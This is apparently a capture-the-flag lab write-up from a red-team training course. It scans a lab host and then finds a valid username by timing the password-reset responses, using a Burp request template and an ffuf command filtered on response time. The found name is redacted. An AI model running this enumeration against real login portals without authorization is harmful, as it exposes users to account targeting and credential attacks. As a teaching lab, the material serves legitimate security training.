---
description: we need to find a valid username on a website
cover: ../.gitbook/assets/hunter-cover.png
coverY: 0
layout:
  width: default
  cover:
    visible: true
    size: full
    mask: radial
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
  anchors:
    visible: true
tags:
  - web
  - ffuf
---

# Hunter

{% embed url="https://www.hacksmarter.org/courses/19723a54-6e4b-410e-b9e3-371f702e0f5c/" %}

## Objective

You are an operator for the **Hack Smarter Red Team**, currently conducting a black-box assessment on a client's external login portal. As part of the initial reconnaissance phase, our OSINT analysts have compiled a list of potential usernames.

You need to identify which one is a valid username for the web application.

## Enumeration

```
└─# rustscan -a 10.0.23.101 -- -sC -sV -Pn -oA Nmap/
.----. .-. .-. .----..---.  .----. .---.   .--.  .-. .-.
| {}  }| { } |{ {__ {_   _}{ {__  /  ___} / {} \ |  `| |
| .-. \| {_} |.-._} } | |  .-._} }\     }/  /\  \| |\  |
`-' `-'`-----'`----'  `-'  `----'  `---' `-'  `-'`-' `-'
The Modern Day Port Scanner.
________________________________________
: http://discord.skerritt.blog         :
: https://github.com/RustScan/RustScan :
 --------------------------------------
Please contribute more quotes to our GitHub https://github.com/rustscan/rustscan

[~] The config file is expected to be at "/root/.rustscan.toml"
[!] File limit is lower than default batch size. Consider upping with --ulimit. May cause harm to sensitive servers
[!] Your file limit is very small, which negatively impacts RustScan's speed. Use the Docker image, or up the Ulimit with '--ulimit 5000'.
Open 10.0.23.101:22
Open 10.0.23.101:80
[~] Starting Script(s)
[>] Running script "nmap -vvv -p {{port}} -{{ipversion}} {{ip}} -sC -sV -Pn -oA Nmap/" on ip 10.0.23.101
Depending on the complexity of the script, results may take some time to appear.
[~] Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-05 16:31 +0530
NSE: Loaded 158 scripts for scanning.
NSE: Script Pre-scanning.
NSE: Starting runlevel 1 (of 3) scan.
Initiating NSE at 16:31
Completed NSE at 16:31, 0.00s elapsed
NSE: Starting runlevel 2 (of 3) scan.
Initiating NSE at 16:31
Completed NSE at 16:31, 0.00s elapsed
NSE: Starting runlevel 3 (of 3) scan.
Initiating NSE at 16:31
Completed NSE at 16:31, 0.00s elapsed
mass_dns: Using DNS server 127.0.2.2
mass_dns: Using DNS server 127.0.2.3
Initiating Parallel DNS resolution of 1 host. at 16:31
mass_dns: 0.00s 1/1 [#: 2, OK: 0, NX: 1, DR: 0, SF: 0, TR: 1, SY: 0]
Completed Parallel DNS resolution of 1 host. at 16:31, 0.50s elapsed
Initiating SYN Stealth Scan at 16:31
Scanning 10.0.23.101 [2 ports]
Discovered open port 80/tcp on 10.0.23.101
Discovered open port 22/tcp on 10.0.23.101
Completed SYN Stealth Scan at 16:31, 0.28s elapsed (2 total ports)
Initiating Service scan at 16:31
Scanning 2 services on 10.0.23.101
Completed Service scan at 16:31, 6.50s elapsed (2 services on 1 host)
NSE: Script scanning 10.0.23.101.
NSE: Starting runlevel 1 (of 3) scan.
Initiating NSE at 16:31
Completed NSE at 16:31, 6.49s elapsed
NSE: Starting runlevel 2 (of 3) scan.
Initiating NSE at 16:31
Completed NSE at 16:31, 0.97s elapsed
NSE: Starting runlevel 3 (of 3) scan.
Initiating NSE at 16:31
Completed NSE at 16:31, 0.00s elapsed
Nmap scan report for 10.0.23.101
Host is up, received user-set (0.24s latency).
Scanned at 2026-12-05 16:31:29 IST for 14s

PORT   STATE SERVICE REASON         VERSION
22/tcp open  ssh     syn-ack ttl 62 OpenSSH 8.9p1 Ubuntu 3ubuntu0.13 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   256 6a:1d:db:16:a0:3e:08:47:0d:a1:23:72:a9:8a:9e:9e (ECDSA)
| ecdsa-sha2-nistp256 AAAAE2VjZHNhLXNoYTItbmlzdHAyNTYAAAAIbmlzdHAyNTYAAABBBN19UMbghU2BpeyU/sd0MISIXUE7RWXDPnueUAu6kMm7BZRmRI3S81bvIZATx0cUyOcjA3N9AFw8RbV/Mr3LCdk=
|   256 cc:54:51:aa:30:c0:d5:87:f5:cd:ff:73:c6:e4:ea:41 (ED25519)
|_ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIN8ZkJY4Wys+asQLKOwxC9g7CgGmbjUEZgsLhVM7D5mt
80/tcp open  http    syn-ack ttl 62 Werkzeug httpd 3.1.4 (Python 3.10.12)
| http-methods:
|_  Supported Methods: GET HEAD OPTIONS
|_http-server-header: Werkzeug/3.1.4 Python/3.10.12
|_http-title: HackSmarter Portal - Login
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

Services : `SSH , HTTP`

### Website

```
http://10.0.23.101/
```

![Website home page](<../.gitbook/assets/image (9).png>)

```
http://10.0.23.101/reset
```

![Password Reset Page](<../.gitbook/assets/image 1 (8).png>)

* Since we are tasked to find a `valid username` we could use `password reset page` to find the `valid username`
* First let’s enter wrong username we know `test` to see the website reponse

![Testing password reset](<../.gitbook/assets/image 2 (8).png>)

* Since every user name whether it is `valid` or `invalid` gives the same response we can’t use `word` or `size` based filters

```
If an account matches that username, a reset link has been sent to the email on file.
```

* So we use `response time` as a filter because `password reset` on a valid user takes time since it has to `perform multiple actions` on the `backend`
* I open `burp` to copy the reset request and create a `request` file and supply that to `ffuf`

![Password reset request on burp](<../.gitbook/assets/image 3 (7).png>)

* I replace the username `test` with `FUZZ` to make `ffuf` fuzz that paramter

```
cat request
```

```
└─# cat request
POST /reset HTTP/1.1
Host: 10.0.23.101
Content-Length: 13
Cache-Control: max-age=0
Accept-Language: en-GB,en;q=0.9
Upgrade-Insecure-Requests: 1
Content-Type: application/x-www-form-urlencoded
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/156.0.0.0 Safari/537.36
Origin: http://10.0.23.101
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/jxl,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Referer: http://10.0.23.101/reset
Accept-Encoding: gzip, deflate, br
Connection: keep-alive

username=FUZZ

```

* I ran `ffuf` using the given `usernames.txt` file

## Finding Valid Username

```
ffuf -request request -request-proto http -w usernames.txt -ft '<500'
```

```
└─# ffuf -request request -request-proto http -w usernames.txt -ft '<500'

        /'___\  /'___\           /'___\
       /\ \__/ /\ \__/  __  __  /\ \__/
       \ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\
        \ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/
         \ \_\   \ \_\  \ \____/  \ \_\
          \/_/    \/_/   \/___/    \/_/

       v2.3.0
________________________________________________

 :: Method           : POST
 :: URL              : http://10.0.23.101/reset
 :: Wordlist         : FUZZ: /home/akhilbangaru/Hack_Smarter/Hunter/usernames.txt
 :: Header           : Accept-Language: en-GB,en;q=0.9
 :: Header           : Content-Type: application/x-www-form-urlencoded
 :: Header           : Referer: http://10.0.23.101/reset
 :: Header           : Host: 10.0.23.101
 :: Header           : Upgrade-Insecure-Requests: 1
 :: Header           : User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/156.0.0.0 Safari/537.36
 :: Header           : Origin: http://10.0.23.101
 :: Header           : Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/jxl,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
 :: Header           : Accept-Encoding: gzip, deflate, br
 :: Header           : Connection: keep-alive
 :: Header           : Cache-Control: max-age=0
 :: Data             : username=FUZZ
 :: Follow redirects : false
 :: Calibration      : false
 :: Timeout          : 10
 :: Threads          : 40
 :: Matcher          : Response status: 200-299,301,302,307,401,403,405,500
 :: Filter           : Response time: <500
________________________________________________

<REDACTED>                    [Status: 200, Size: 1984, Words: 468, Lines: 52, Duration: 1180ms]
:: Progress: [301/301] :: Job [1/1] :: 59 req/sec :: Duration: [0:00:05] :: Errors: 0 ::

```

* We found our valid user

<figure><img src="../.gitbook/assets/image (17).png" alt=""><figcaption></figcaption></figure>
